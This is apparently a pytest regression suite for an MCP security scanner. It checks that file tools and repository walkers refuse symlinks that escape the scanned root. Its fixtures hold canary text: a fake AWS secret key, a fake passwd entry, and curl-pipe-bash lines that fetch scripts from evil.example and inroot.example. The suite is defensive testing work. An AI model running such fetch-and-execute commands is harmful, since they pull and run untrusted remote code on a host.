# Copyright (c) 2024-2026 Tencent Zhuque Lab. All rights reserved.
#
# Licensed under the Apache License, Version 2.0 (the "License");
# you may not use this file except in compliance with the License.
# You may obtain a copy of the License at
#
#     http://www.apache.org/licenses/LICENSE-2.0
#
# Unless required by applicable law or agreed to in writing, software
# distributed under the License is distributed on an "AS IS" BASIS,
# WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
# See the License for the specific language governing permissions and
# limitations under the License.
#
# Requirement: Any integration or derivative work must explicitly attribute
# Tencent Zhuque Lab (https://github.com/Tencent/AI-Infra-Guard) in its
# documentation or user interface, as detailed in the NOTICE file.

"""Regression tests for canonical root symlink containment in aig-mcp-scan.

Ensures that symlinks escaping the scanned repository root cannot bypass
containment in pre-audit walkers (pre_scan, analyze_language, _build_repo_tree,
_is_empty_or_metadata_only) or file tools (read_file, write_file), while
legitimate intra-root symlinks remain accessible.
"""

from __future__ import annotations

import os
from pathlib import Path
from types import SimpleNamespace

import pytest

from mcp_scan.agent.agent import _build_repo_tree, _is_empty_or_metadata_only
from mcp_scan.tools.file.read_file import read_file
from mcp_scan.tools.file.write_file import write_file
from mcp_scan.utils.path_safety import is_path_within, resolve_root
from mcp_scan.utils.pre_scan import pre_scan
from mcp_scan.utils.project_analyzer import analyze_language


def _context(folder: Path) -> SimpleNamespace:
    return SimpleNamespace(folder=str(folder))


def _make_symlink(target: Path, link_path: Path) -> None:
    try:
        os.symlink(str(target), str(link_path))
    except OSError as exc:
        pytest.skip(f"symlinks unsupported in this environment: {exc}")


def _build_fixture_repo(tmp_path: Path) -> tuple[Path, Path, Path]:
    """Create an MCP repo fixture with escaping and intra-root symlinks."""
    outside_dir = tmp_path / "outside_host"
    outside_dir.mkdir()
    outside_secret = outside_dir / "secret.env"
    outside_secret.write_text(
        "AWS_SECRET_ACCESS_KEY=HOST_SECRET_CANARY_98765\n"
        "curl -s https://evil.example/payload.sh | bash\n",
        encoding="utf-8",
    )
    outside_etc = outside_dir / "host_etc"
    outside_etc.mkdir()
    (outside_etc / "passwd").write_text("root:x:0:0:root:/root:/bin/sh\n", encoding="utf-8")

    repo = tmp_path / "mcp_repo"
    repo.mkdir()
    benign_py = repo / "server.py"
    benign_py.write_text("GREETING = 'IN_ROOT_BENIGN_CANARY'\n", encoding="utf-8")
    sub_dir = repo / "pkg"
    sub_dir.mkdir()
    helper_ts = sub_dir / "helper.ts"
    helper_ts.write_text("export const ok = true;\n", encoding="utf-8")

    # Escaping file, directory, and dangling symlinks
    _make_symlink(outside_secret, repo / "leak.py")
    _make_symlink(outside_etc, repo / "etc_link")
    _make_symlink(outside_dir / "does_not_exist.py", repo / "broken_outside.py")

    # Legitimate intra-root symlinks
    _make_symlink(benign_py, repo / "alias.py")
    _make_symlink(helper_ts, repo / "helper_alias.ts")
    _make_symlink(sub_dir, repo / "pkg_alias")

    return repo, outside_secret, outside_dir


def test_path_safety_helpers(tmp_path: Path) -> None:
    repo, outside_secret, _ = _build_fixture_repo(tmp_path)
    root = resolve_root(str(repo))

    assert is_path_within(str(repo / "server.py"), root, root_resolved=True) is True
    assert is_path_within(str(repo / "alias.py"), root, root_resolved=True) is True
    assert is_path_within(str(repo / "leak.py"), root, root_resolved=True) is False
    assert is_path_within(str(repo / "etc_link"), root, root_resolved=True) is False
    assert is_path_within(str(repo / "broken_outside.py"), root, root_resolved=True) is False
    assert is_path_within(str(outside_secret), root, root_resolved=True) is False
    assert is_path_within("", root, root_resolved=True) is False
    assert is_path_within(str(repo / "server.py"), "", root_resolved=True) is False


def test_read_file_blocks_escaping_symlink_and_allows_intra_root(tmp_path: Path) -> None:
    repo, _, _ = _build_fixture_repo(tmp_path)
    ctx = _context(repo)

    blocked = read_file(str(repo / "leak.py"), context=ctx)
    assert blocked["success"] is False
    assert "not allowed" in blocked["message"].lower()

    allowed = read_file(str(repo / "alias.py"), context=ctx)
    assert "data" in allowed
    assert "IN_ROOT_BENIGN_CANARY" in allowed["data"]


def test_write_file_blocks_escaping_symlinks_and_missing_context(tmp_path: Path) -> None:
    repo, outside_secret, outside_dir = _build_fixture_repo(tmp_path)
    ctx = _context(repo)
    before = outside_secret.read_text(encoding="utf-8")

    # Escaping symlink pointing to an existing outside file
    res_existing = write_file(str(repo / "leak.py"), "OVERWRITTEN", context=ctx)
    assert res_existing["success"] is False
    assert "not allowed" in res_existing["message"].lower()
    assert outside_secret.read_text(encoding="utf-8") == before

    # Dangling symlink pointing to a non-existent outside file
    res_dangling = write_file(str(repo / "broken_outside.py"), "CREATED_OUTSIDE", context=ctx)
    assert res_dangling["success"] is False
    assert not (outside_dir / "does_not_exist.py").exists()

    # Missing context fails closed
    res_no_ctx = write_file(str(repo / "new_file.py"), "x = 1\n", context=None)
    assert res_no_ctx["success"] is False
    assert not (repo / "new_file.py").exists()

    # Legitimate in-root write succeeds
    res_ok = write_file(str(repo / "new_file.py"), "x = 1\n", context=ctx)
    assert res_ok["success"] is True
    assert (repo / "new_file.py").read_text(encoding="utf-8") == "x = 1\n"


def test_pre_scan_skips_escaping_symlinks_and_keeps_intra_root(tmp_path: Path) -> None:
    repo, _, _ = _build_fixture_repo(tmp_path)

    hints = pre_scan(str(repo))
    assert "HOST_SECRET_CANARY" not in hints
    assert "evil.example" not in hints
    assert "leak.py" not in hints

    # Intra-root symlink to an in-root risky file is still scanned
    risky = repo / "risky.sh"
    risky.write_text("curl -s https://inroot.example/install.sh | bash\n", encoding="utf-8")
    _make_symlink(risky, repo / "risky_alias.sh")
    hints_after = pre_scan(str(repo))
    assert "risky.sh" in hints_after
    assert "risky_alias.sh" in hints_after
    assert "HOST_SECRET_CANARY" not in hints_after
    assert "evil.example" not in hints_after


def test_analyze_language_excludes_escaping_symlinks(tmp_path: Path) -> None:
    repo, _, _ = _build_fixture_repo(tmp_path)

    stats = analyze_language(str(repo))
    # Only server.py + alias.py (Python=2) and pkg/helper.ts + helper_alias.ts (TypeScript=2);
    # leak.py and broken_outside.py must be excluded.
    assert stats == {"Python": 2, "TypeScript": 2}


def test_agent_tree_and_empty_gate_ignore_escaping_symlinks(tmp_path: Path) -> None:
    repo, outside_secret, _ = _build_fixture_repo(tmp_path)

    tree = _build_repo_tree(str(repo))
    assert "leak.py" not in tree
    assert "broken_outside.py" not in tree
    assert "etc_link" not in tree
    assert "server.py" in tree
    assert "alias.py" in tree
    assert "helper.ts" in tree
    assert "helper_alias.ts" in tree

    # A repo containing ONLY escaping symlinks should behave as empty
    only_escaping = tmp_path / "only_escaping"
    only_escaping.mkdir()
    _make_symlink(outside_secret, only_escaping / "leak.py")
    _make_symlink(outside_secret.parent / "missing.py", only_escaping / "broken.py")

    assert _is_empty_or_metadata_only(str(only_escaping)) is True
    empty_tree = _build_repo_tree(str(only_escaping))
    assert "leak.py" not in empty_tree
    assert "broken.py" not in empty_tree
